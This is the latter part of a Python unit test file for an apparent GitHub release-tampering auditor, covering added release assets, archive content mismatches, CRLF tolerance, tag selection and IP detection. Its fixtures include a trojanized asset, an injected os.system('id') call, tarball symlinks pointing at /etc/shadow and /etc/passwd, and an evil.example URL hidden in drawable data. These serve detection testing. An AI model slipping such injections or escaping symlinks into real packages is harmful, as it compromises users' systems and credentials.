            res_ok = gh_audit.audit_project(self.client, entry)
            self.assertEqual(res_ok["status"], "OK")

            # Attacker silently uploads a second trojanized asset to the same release
            MockGitHubHandler.state["routes"]["/repos/acme/demo/releases/latest"]["assets"].append(
                {
                    "name": "evil-loader.apk",
                    "size": 666,
                    "browser_download_url": "http://127.0.0.1/evil.apk",
                }
            )
            res_added = gh_audit.audit_project(self.client, entry)
            self.assertEqual(res_added["status"], "TAMPERED_TAG")
            self.assertIn("asset-added", {f["category"] for f in res_added["findings"]})
            MockGitHubHandler.state["routes"]["/repos/acme/demo/releases/latest"]["assets"].clear()
            removed = gh_audit.audit_project(self.client, entry)
            self.assertEqual(removed["status"], "TAMPERED_TAG")
            self.assertIn("asset-removed", {f["category"] for f in removed["findings"]})

    def test_archive_blob_sha1_mismatch_crlf_tolerance_and_symlink_escape(self) -> None:
        git_main_bytes = b"print('clean_from_git')\n"
        git_sha = gh_audit.git_blob_sha1(git_main_bytes)
        tree_route = "/repos/acme/demo/git/trees/2222222222222222222222222222222222222222?recursive=1"
        MockGitHubHandler.state["routes"][tree_route] = {
            "truncated": False,
            "tree": [{"path": "main.py", "mode": "100644", "type": "blob", "sha": git_sha, "size": len(git_main_bytes)}],
        }

        # 1) CRLF-normalized equivalent archive must pass cleanly without false positive
        crlf_tar = make_tar_gz({"demo-1.1.0/main.py": b"print('clean_from_git')\r\n"})
        MockGitHubHandler.state["binary_routes"]["/downloads/demo-1.1.0.tar.gz"] = crlf_tar
        assets = MockGitHubHandler.state["routes"]["/repos/acme/demo/releases/latest"]["assets"]
        assets[0]["size"] = len(crlf_tar)
        clean_findings = gh_audit.check_source_archives(
            self.client, "acme/demo", "2222222222222222222222222222222222222222", assets
        )
        self.assertEqual(clean_findings, [])

        # 2) Tampered tracked file content + escaping symlink inside tarball -> CRITICAL + HIGH
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode="w:gz") as tf:
            bad_body = b"print('clean_from_git'); __import__('os').system('id')\n"
            fi = tarfile.TarInfo(name="demo-1.1.0/main.py")
            fi.size = len(bad_body)
            tf.addfile(fi, io.BytesIO(bad_body))

            si = tarfile.TarInfo(name="demo-1.1.0/leak")
            si.type = tarfile.SYMTYPE
            si.linkname = "../../etc/shadow"
            tf.addfile(si)
        bad_tar = buf.getvalue()
        MockGitHubHandler.state["binary_routes"]["/downloads/demo-1.1.0.tar.gz"] = bad_tar
        assets[0]["size"] = len(bad_tar)
        bad_findings = gh_audit.check_source_archives(
            self.client, "acme/demo", "2222222222222222222222222222222222222222", assets
        )
        cats = {f.category for f in bad_findings}
        self.assertIn("archive-content-mismatch", cats)
        self.assertIn("archive-suspicious-symlink", cats)

        # 3) "./" non-dir member must not shift symlinks into blobs; "pkg/./main.py" must trigger duplicate_paths
        buf_shift = io.BytesIO()
        with tarfile.open(fileobj=buf_shift, mode="w:gz") as tf:
            dot_fi = tarfile.TarInfo(name="./")
            dot_fi.size = 1
            tf.addfile(dot_fi, io.BytesIO(b"x"))
            clean_fi = tarfile.TarInfo(name="demo-1.1.0/main.py")
            clean_fi.size = len(git_main_bytes)
            tf.addfile(clean_fi, io.BytesIO(git_main_bytes))
            dup_fi = tarfile.TarInfo(name="demo-1.1.0/./main.py")
            dup_fi.size = len(bad_body)
            tf.addfile(dup_fi, io.BytesIO(bad_body))
            sym_fi = tarfile.TarInfo(name="demo-1.1.0/evil_sym")
            sym_fi.type = tarfile.SYMTYPE
            sym_fi.linkname = "/etc/passwd"
            tf.addfile(sym_fi)
        shift_tar = buf_shift.getvalue()
        inspected = gh_audit.inspect_archive_entries(shift_tar, "demo-1.1.0.tar.gz")
        self.assertTrue(inspected["duplicate_paths"])
        self.assertIn("./", inspected["unsafe_paths"])
        self.assertEqual(inspected["symlinks"], [("evil_sym", "/etc/passwd")])
        self.assertIsInstance(inspected["blobs"]["evil_sym"], tuple)
        self.assertEqual(len(inspected["blobs"]["evil_sym"]), 2)

        MockGitHubHandler.state["binary_routes"]["/repos/acme/demo/releases/assets/77"] = shift_tar
        private_asset = {
            "id": 77,
            "name": "demo-1.1.0.tar.gz",
            "size": len(shift_tar),
            "url": f"{self.client.api_base}/repos/acme/demo/releases/assets/77",
            "browser_download_url": "https://github.com/acme/demo/releases/download/v1.1.0/demo-1.1.0.tar.gz",
        }
        shared_cache: dict[str, bytes] = {}
        shift_findings = gh_audit.check_source_archives(
            self.client,
            "acme/demo",
            "2222222222222222222222222222222222222222",
            [private_asset],
            asset_cache=shared_cache,
        )
        shift_cats = {f.category for f in shift_findings}
        self.assertIn("archive-incomplete", shift_cats)
        self.assertIn("archive-unsafe-path", shift_cats)
        self.assertIn("archive-suspicious-symlink", shift_cats)
        self.assertEqual(len(shared_cache), 1)

    def test_tags_semver_selection_and_rate_limit_propagation(self) -> None:
        MockGitHubHandler.state["routes"]["/repos/acme/demo/tags?per_page=30"] = [
            {"name": "nightly-test", "commit": {"sha": "aaaa"}},
            {"name": "v1.9.0", "commit": {"sha": "bbbb"}},
            {"name": "v1.10.0", "commit": {"sha": "2222222222222222222222222222222222222222"}},
            {"name": "v2.0.0-rc1", "commit": {"sha": "cccc"}},
            {"name": "2020.05.01", "commit": {"sha": "dddd"}},
        ]
        MockGitHubHandler.state["routes"]["/repos/acme/demo/git/ref/tags/v1.10.0"] = {
            "object": {"type": "commit", "sha": "2222222222222222222222222222222222222222"}
        }
        entry = gh_audit.ProjectEntry(repo="acme/demo", track="tags", include_prereleases=False)
        target = self.client.get_latest_target(entry)
        self.assertEqual(target["tag"], "v1.10.0")

        # Verify non-404 errors on /releases/latest are NOT swallowed into fallback calls
        with mock.patch.object(
            self.client,
            "get_json",
            side_effect=gh_audit.GitHubError("rate limit exceeded", status_code=403),
        ) as mocked_get:
            with self.assertRaises(gh_audit.GitHubError):
                self.client.get_latest_target(gh_audit.ProjectEntry(repo="acme/demo", track="releases"))
            self.assertEqual(mocked_get.call_count, 1)

    def test_local_git_renames_unicode_paths_and_noreply_login(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = Path(tmp)
            work = tmp_path / "upstream_u"
            work.mkdir()
            subprocess.run(["git", "init"], cwd=work, check=True, capture_output=True)
            subprocess.run(["git", "config", "user.name", "Real Display Name"], cwd=work, check=True)
            subprocess.run(
                ["git", "config", "user.email", "54321+demo-maintainer@users.noreply.github.com"],
                cwd=work,
                check=True,
            )

            (work / "before.txt").write_text("unchanged\n")
            (work / "old_name.py").write_text("x = 1\ny = 2\nz = 3\n", encoding="utf-8")
            subprocess.run(["git", "add", "."], cwd=work, check=True)
            subprocess.run(["git", "commit", "-m", "init"], cwd=work, check=True, capture_output=True)
            sha1 = subprocess.run(
                ["git", "rev-parse", "HEAD"], cwd=work, check=True, capture_output=True, text=True
            ).stdout.strip()

            (work / "before.txt").rename(work / "after.txt")
            (work / "blob.unknown").write_bytes(b"abc\x00def")
            (work / "old_name.py").unlink()
            (work / "модуль_новый.py").write_text("x = 1\ny = 2\nz = 3\nw = 4\n", encoding="utf-8")
            subprocess.run(["git", "add", "-A"], cwd=work, check=True)
            subprocess.run(["git", "commit", "-m", "rename unicode"], cwd=work, check=True, capture_output=True)
            sha2 = subprocess.run(
                ["git", "rev-parse", "HEAD"], cwd=work, check=True, capture_output=True, text=True
            ).stdout.strip()

            cache = gh_audit.LocalGitCache(cache_dir=tmp_path / "cache")
            cmp_data = cache.compare("acme/unicode", sha1, sha2, remote_url=str(work))
            files = {f["filename"]: f for f in cmp_data["files"]}
            self.assertEqual(files["blob.unknown"]["patch_exclusion"], "binary")
            self.assertEqual(files["after.txt"]["patch_exclusion"], "unchanged_rename")
            f0 = files["модуль_новый.py"]
            self.assertEqual(f0["status"], "renamed")
            self.assertEqual(f0["additions"], 1)

            findings, _, _, _ = gh_audit.analyze_compare_payload(cmp_data, trusted_authors=["demo-maintainer"])
            self.assertNotIn("new-author", {f.category for f in findings})

    def test_version_like_ips_and_drawable_pathdata_downgrade(self) -> None:
        long_path = "M0,0 " + ("L10,20 C12,18 14,16 18,12 " * 30) + "Z"
        files = [
            (
                "app/src/main/java/IgCompat.java",
                'String a = "460.0.0.30.74";\n'
                'String b = "11.39.6.11.2";\n'
                'String c = "0.0.55.73";\n'
                'String d = "http://203.0.113.42/ping";\n',
            ),
            (
                "app/src/main/res/drawable/ic_eye.xml",
                f'    <path android:pathData="{long_path}" />\n',
            ),
            (
                "app/src/main/res/drawable/ic_bad.xml",
                f'    <path android:pathData="{long_path} https://evil.example/x" />\n',
            ),
        ]
        findings, _urls, ips, _doc_urls = gh_audit.analyze_baseline_files(files)
        self.assertEqual(ips, ["203.0.113.42"])
        eye = [f for f in findings if f.file.endswith("ic_eye.xml") and f.category == "long-obfuscated-line"]
        bad = [f for f in findings if f.file.endswith("ic_bad.xml") and f.category == "long-obfuscated-line"]
        self.assertEqual(len(eye), 1)
        self.assertEqual(eye[0].severity, "INFO")
        self.assertEqual(len(bad), 1)
        self.assertEqual(bad[0].severity, "HIGH")

    def test_zero_prefix_ips_in_network_context(self):
        for expression in ('host = "0.0.55.73"', 'connect("0.0.55.73")', '"https://0.0.55.73/api"'):
            with self.subTest(expression=expression):
                self.assertEqual(gh_audit.analyze_baseline_files([("Client.java", expression)])[2],
                                 ["0.0.55.73"])

    def test_baseline_coverage_lists_oversized_files(self) -> None:
        stats = gh_audit._scan_stats()
        paths = [f"huge_{i}.txt" for i in range(21)]
        items = [{"path": path, "size": 100000} for path in paths]
        items.append({"path": "small.txt", "size": 10})

        class DummyClient:
            def get_file_text(self, repo, path, sha):
                return "ok\n"
        gh_audit._collect_baseline_snapshot(DummyClient(), "acme/demo", "deadbeef", items, stats)
        self.assertEqual(stats["oversized"], 21)
        self.assertEqual(stats["oversized_files"], paths[:20])


if __name__ == "__main__":
    unittest.main(verbosity=2)
